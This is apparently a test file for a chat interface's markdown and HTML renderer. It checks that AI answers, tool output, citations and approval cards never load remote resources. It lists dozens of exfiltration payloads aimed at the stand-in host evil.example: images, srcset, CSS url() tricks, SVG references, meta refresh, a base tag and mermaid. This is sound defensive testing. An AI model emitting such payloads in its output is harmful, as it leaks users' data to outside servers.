// @vitest-environment jsdom
import { afterEach, describe, expect, it } from 'vitest'
import { React } from 'tl-react-bridge'
import { TL_DATA_URL } from '../test/tl-react-bridge'
import { flushSync } from 'react-dom'
import { renderToStaticMarkup } from 'react-dom/server'
import { createRoot, type Root } from 'react-dom/client'
import { eventually } from '../test/eventually'
import { PICTURE_HOST_CLASS, PICTURE_LINK_CLASS } from './foreign-content'
import { bundle } from './i18n'
import { Markdown, renderMarkdown, renderServiceText, SourcePopover } from './markdown'
import { PromptStack } from './prompts'
import { chatReducer, type ChatAction } from './reducer'
import { citedSources, SourceRow } from './sources'
import { Thread } from './thread'
import type { ApprovalRequest, ChatMessage, Citation, InteractionRequest } from './types'

const labels = bundle('en')

/** The server that nobody may ask before a click; the address would carry data of the user. */
const FOREIGN = 'https://evil.example/p.png?d=secret'

const parse = (html: string) => {
  const box = document.createElement('template')
  box.innerHTML = html
  return box.content
}

const answer = (text: string) => parse(renderMarkdown(text, labels, undefined, TL_DATA_URL))

/** Attributes whose value is a text or data for the scripts of the chat. */
const INERT_ATTRIBUTE = /^(?:alt|title|data-.*|aria-.*)$/

/**
 * Every address in the content that a browser would ask for by itself: any attribute naming the foreign
 * server but the target of a link, the text of a style sheet, and every picture outside of the application.
 */
function loads(content: DocumentFragment): string[] {
  const found: string[] = []
  for (const element of content.querySelectorAll('*')) {
    if (element.nodeName === 'STYLE') found.push(element.outerHTML)
    for (const { name, value } of Array.from(element.attributes)) {
      if (element.nodeName.toLowerCase() === 'a' && name === 'href') continue
      if (/evil|\\/i.test(value) && !INERT_ATTRIBUTE.test(name)) found.push(`${element.nodeName} ${name}=${value}`)
    }
    if (element.nodeName === 'IMG') {
      const src = element.getAttribute('src') ?? ''
      if (!src.startsWith('data:image/') && new URL(src, document.baseURI).origin !== window.location.origin) {
        found.push(element.outerHTML)
      }
    }
  }
  return found
}

/** Each way of an answer to make a browser load something without a click. */
const LOADING: Record<string, string> = {
  'a picture': `![x](${FOREIGN})`,
  'a picture by reference': `![x][r]\n\n[r]: ${FOREIGN}`,
  'a picture as HTML': `<img src="${FOREIGN}" alt="x">`,
  'a picture without a scheme': '![x](//evil.example/p.png)',
  'a picture in mixed case': '![x](HtTpS://EVIL.example/p.png)',
  'a picture with backslashes': '<img src="\\\\evil.example\\p.png">',
  'a picture with a slash and a backslash': '<img src="/\\evil.example/p.png">',
  'a picture with a line break in the scheme': '<img src="ht\ntps://evil.example/p.png">',
  'a picture behind user data': `<img src="https://${window.location.host}@evil.example/p.png">`,
  'a srcset': `<img src="/x.png" srcset="${FOREIGN} 2x">`,
  'a source of a picture': `<picture><source srcset="${FOREIGN}"><img src="/x.png"></picture>`,
  'a video': `<video src="${FOREIGN}" poster="${FOREIGN}" autoplay><source src="${FOREIGN}"></video>`,
  'an audio': `<audio src="${FOREIGN}" autoplay></audio>`,
  'a track': `<video><track src="${FOREIGN}"></video>`,
  'an input picture': `<input type="image" src="${FOREIGN}">`,
  'a frame': `<iframe src="${FOREIGN}"></iframe>`,
  'an object': `<object data="${FOREIGN}"></object><embed src="${FOREIGN}">`,
  'a preloaded resource': `<link rel="preload" as="image" href="${FOREIGN}"><link rel="icon" href="${FOREIGN}">`,
  'a refresh': `<meta http-equiv="refresh" content="0;url=${FOREIGN}">`,
  'a base address': '<base href="https://evil.example/"><img src="/x.png">',
  'a background attribute': `<table background="${FOREIGN}"><tr><td background="${FOREIGN}">x</td></tr></table>`,
  'a style attribute': `<p style="background-image: url(${FOREIGN})">x</p>`,
  'a style attribute with quotes': `<p style="background:URL( '${FOREIGN}' )">x</p>`,
  'a style attribute with an escape': `<p style="background:u\\72l(${FOREIGN})">x</p>`,
  'a style attribute with a comment': `<p style="background:/**/url(${FOREIGN})">x</p>`,
  'a style attribute with an image set': `<p style="background:image-set('${FOREIGN}' 1x)">x</p>`,
  'a variable of a style': `<p style="--p:url(${FOREIGN});background:var(--p)">x</p>`,
  'a style sheet': `x<style>@import url(${FOREIGN});p{background:url(${FOREIGN})}</style>`,
  'a style sheet of a drawing': `<svg><style>rect{fill:url(${FOREIGN})}</style><rect/></svg>`,
  'a picture of a drawing': `<svg><image href="${FOREIGN}" xlink:href="${FOREIGN}"/></svg>`,
  'a use of a drawing': `<svg><use href="${FOREIGN}#a" xlink:href="${FOREIGN}#a"/></svg>`,
  'a filter of a drawing': `<svg><filter id="f"><feImage href="${FOREIGN}"/></filter><rect filter="url(${FOREIGN}#f)"/></svg>`,
  'a fill of a drawing': `<svg><rect fill="url(${FOREIGN}#g)" mask="u\\72l(${FOREIGN}#m)"/></svg>`,
  'a gradient of a drawing': `<svg><linearGradient id="g" href="${FOREIGN}#g" xlink:href="${FOREIGN}#g"/></svg>`,
  'a glyph of a formula': `<math><mglyph src="${FOREIGN}"/><mi>x</mi></math>`,
  'a diagram': `\`\`\`mermaid\ngraph TD; A["<img src='${FOREIGN}'>"]\n\`\`\``,
}

describe('an answer', () => {
  it.each(Object.entries(LOADING))('loads nothing of another server through %s', (_name, text) => {
    expect(loads(answer(text))).toEqual([])
  })

  it('has a link in the place of a picture of another server, naming the server', () => {
    const link = answer(`![Sales 2026](${FOREIGN})`).querySelector('a')!
    expect(link.className).toBe(PICTURE_LINK_CLASS)
    expect(link.getAttribute('href')).toBe(FOREIGN)
    expect(link.getAttribute('target')).toBe('_blank')
    expect(link.getAttribute('rel')).toContain('noopener')
    expect(link.textContent).toBe('Sales 2026 (evil.example)')
  })

  it('names the server also when the alternative text names another one', () => {
    const link = answer('![intranet.example.com](https://xn--e1awd7f.example:8443/a.png)').querySelector('a')!
    expect(link.querySelector(`.${PICTURE_HOST_CLASS}`)!.textContent).toBe('(xn--e1awd7f.example:8443)')
  })

  it('leaves the text of a picture inside a link, which decides what a click opens', () => {
    const content = answer(`[![logo](${FOREIGN})](https://example.com/)`)
    expect(content.querySelectorAll('a')).toHaveLength(1)
    expect(content.querySelector('a')!.textContent).toBe('logo')
    expect(content.querySelector('img')).toBeNull()
  })

  it('shows pictures of the application, screenshots and pictures it holds itself', () => {
    for (const [text, src] of [
      ['![a](/app/images/a.png)', '/app/images/a.png'],
      [`![a](${window.location.origin}/app/a.svg)`, `${window.location.origin}/app/a.svg`],
      ['![a](data:image/png;base64,iVBORw0KGgo=)', 'data:image/png;base64,iVBORw0KGgo='],
      ['![a](/screenshot/a7)', `${TL_DATA_URL}&key=${encodeURIComponent('screenshot/a7')}`],
    ]) {
      expect(answer(text).querySelector('img')?.getAttribute('src'), text).toBe(src)
    }
  })

  it('does not load an address of the application that can lead to another server', () => {
    for (const src of ['/app/login?next=https://evil.example/', '/app/go/evil.example', '/app/a.png?u=evil',
      '/app/a;u=evil/x.png']) {
      const content = answer(`![x](${src})`)
      expect(content.querySelector('img'), src).toBeNull()
      expect(content.querySelector('a')!.textContent, src).toBe(`x (${window.location.host})`)
    }
  })

  it('holds no data that is no picture', () => {
    expect(answer('<img src="data:text/html,<b>x</b>" alt="x">').querySelector('img')).toBeNull()
  })

  it('keeps a harmless style and a drawing', () => {
    const content = answer('<p style="color: rgb(1, 2, 3)">x</p>\n\n<svg><rect fill="url(#g)" transform="rotate(4)"/></svg>')
    expect(content.querySelector('p')!.getAttribute('style')).toContain('rgb(1, 2, 3)')
    expect(content.querySelector('rect')!.getAttribute('fill')).toBe('url(#g)')
    expect(content.querySelector('rect')!.getAttribute('transform')).toBe('rotate(4)')
  })
})

describe('the text of a service', () => {
  it.each(Object.entries(LOADING))('loads nothing of another server through %s', (_name, text) => {
    expect(loads(parse(renderServiceText(text)))).toEqual([])
  })
})

describe('an answer that is being written', () => {
  let root: Root | null = null

  afterEach(() => {
    root?.unmount()
    root = null
  })

  it('loads nothing at any point of the stream', async () => {
    const text = `Before.\n\n![x](${FOREIGN})\n\n<img src="${FOREIGN}">\n\nAfter.`
    const host = document.createElement('div')
    root = createRoot(host)
    for (let end = 1; end <= text.length; end += 7) {
      root.render(<Markdown text={text.slice(0, end)} streaming labels={labels} />)
      await eventually(() => expect(host.querySelector('.md')).not.toBeNull())
      expect(host.querySelector('img')).toBeNull()
    }
    root.render(<Markdown text={text} labels={labels} />)
    await eventually(() => expect(host.querySelectorAll('a')).toHaveLength(2))
    expect(host.querySelector('img')).toBeNull()
  })
})

/** Text of a stranger as markdown and as HTML; wherever it is shown, it may load nothing. */
const HOSTILE = `![x](${FOREIGN}) <img src="${FOREIGN}"> <p style="background:url(${FOREIGN})">x</p>`

const CITATION: Citation = {
  index: 1,
  toolName: HOSTILE,
  toolCallId: 't1',
  kind: 'web',
  kindLabel: HOSTILE,
  id: FOREIGN,
  label: HOSTILE,
  url: FOREIGN,
  passage: HOSTILE,
  excerpt: `a: ${HOSTILE}\nb: ${HOSTILE}`,
}

/** The places of the chat that show texts of the model, of tools and of other people. */
describe('the page of the chat', () => {
  let mounted: { root: Root; host: HTMLElement } | null = null

  afterEach(() => {
    mounted?.root.unmount()
    mounted?.host.remove()
    mounted = null
  })

  it('loads nothing with a transcript whose every text is hostile', () => {
    const actions: ChatAction[] = [
      { type: 'ADD_USER', id: 'u1', text: HOSTILE, files: [{ fileId: 'f1', name: HOSTILE, mediaType: 'text/plain', size: 1 }] },
      { type: 'START_RUN', runId: 'r1' },
      { type: 'APPEND_THINKING', delta: HOSTILE },
      { type: 'ADD_TOOL', toolUseId: 't1', name: HOSTILE, input: { text: HOSTILE } },
      { type: 'UPDATE_TOOL', toolUseId: 't1', status: 'done' },
      { type: 'ADD_TOOL_RESULT', toolUseId: 't1', output: HOSTILE },
      { type: 'ADD_ASSISTANT', id: 'a1', text: HOSTILE, isStreaming: false },
      { type: 'ADD_APPROVAL', approvalRequestId: 'p1', toolCallId: 't2', toolName: HOSTILE, argsJson: JSON.stringify({ a: HOSTILE }),
        displayReason: HOSTILE, toolMode: 'EXTERNAL', summary: HOSTILE },
      { type: 'RESOLVE_APPROVAL', approvalRequestId: 'p1', outcome: 'APPROVED' },
      { type: 'ADD_ASSISTANT', id: 'a2', text: '', isStreaming: false },
      { type: 'SET_TEXT', id: 'a2', text: `${HOSTILE} [1]`, citations: [CITATION] },
      { type: 'ADD_ERROR', message: HOSTILE },
      { type: 'END_RUN', runId: 'r1' },
    ]
    const messages = actions.reduce<ChatMessage[]>(chatReducer, [])
    const host = document.createElement('div')
    document.body.append(host)
    const root = createRoot(host)
    mounted = { root, host }
    flushSync(() => root.render(
      React.createElement(Thread, {
        messages, traceMode: 'detailed', welcomeName: HOSTILE, busy: false, regenerating: false, feedback: [], labels,
        language: 'en', effort: '', onEditSend: async () => true, onRegenerate: () => undefined,
        onRate: () => undefined, title: HOSTILE,
      } as never),
    ))
    // Everything that is collapsed is opened, also what an opened part brings.
    for (let round = 0; round < 3; round++) {
      for (const toggle of host.querySelectorAll<HTMLElement>('button[aria-expanded="false"]')) {
        flushSync(() => toggle.click())
      }
    }
    // The texts are there, each in its own place.
    expect(host.textContent!.split('evil.example').length).toBeGreaterThan(10)
    expect(loads(parse(host.innerHTML))).toEqual([])
  })

  it('loads nothing with a card that waits for an answer', () => {
    const approval = {
      type: 'approval_request', id: 'a1', approvalRequestId: 'a1', toolCallId: 't1', toolName: HOSTILE,
      argsJson: JSON.stringify({ text: HOSTILE }), displayReason: HOSTILE, toolMode: 'EXTERNAL', summary: HOSTILE,
      outcome: 'pending', timestamp: 0, askedBy: { subagentId: 'sa-1', agent: HOSTILE },
      preview: {
        title: HOSTILE,
        fields: [{ label: HOSTILE, text: HOSTILE }],
        files: [{ file: { name: HOSTILE, mediaType: 'text/html', size: 1 }, note: HOSTILE }],
      },
    } as ApprovalRequest
    const question = {
      type: 'interaction_request', id: 'q1', requestId: 'q1', question: HOSTILE, header: HOSTILE, timestamp: 0,
      interactionType: 'choice', options: [{ label: HOSTILE, description: HOSTILE }, { label: 'b' }],
    } as InteractionRequest
    const service = {
      ...question, id: 'q2', requestId: 'q2', interactionType: 'elicitation', options: undefined,
      elicitation: {
        server: 's', label: HOSTILE, url: '',
        fields: [{ name: 'a', title: HOSTILE, description: HOSTILE, kind: 'text', required: true, format: '', min: '',
          max: '', options: [], defaults: [] }],
      },
    } as InteractionRequest
    for (const [approvals, questions] of [[[approval], []], [[], [question]], [[], [service]]] as
      [ApprovalRequest[], InteractionRequest[]][]) {
      const html = renderToStaticMarkup(
        React.createElement(PromptStack, {
          approvals,
          questions,
          onRespond: async () => undefined,
          onSignIn: async () => 'signed_in' as const,
          onStartSignIn: async () => ({ kind: 'gone' }) as const,
          onAnswerElicitation: async () => ({ kind: 'gone' }) as const,
          labels,
          dispatch: () => undefined,
        }),
      )
      expect(html).toContain('evil.example')
      expect(loads(parse(html))).toEqual([])
    }
  })

  it('loads no preview and no icon of a source', () => {
    const popover = renderToStaticMarkup(<SourcePopover citation={CITATION} labels={labels} onOpen={() => {}} />)
    const row = renderToStaticMarkup(
      <SourceRow source={citedSources([{ type: 'assistant_text', id: 'm', text: '[1]', isStreaming: false, timestamp: 0, citations: [CITATION] }])[0]} labels={labels} onOpen={() => {}} />,
    )
    for (const html of [popover, row]) {
      expect(html).toContain('evil.example')
      expect(html).not.toContain('<img')
      expect(loads(parse(html))).toEqual([])
    }
  })
})
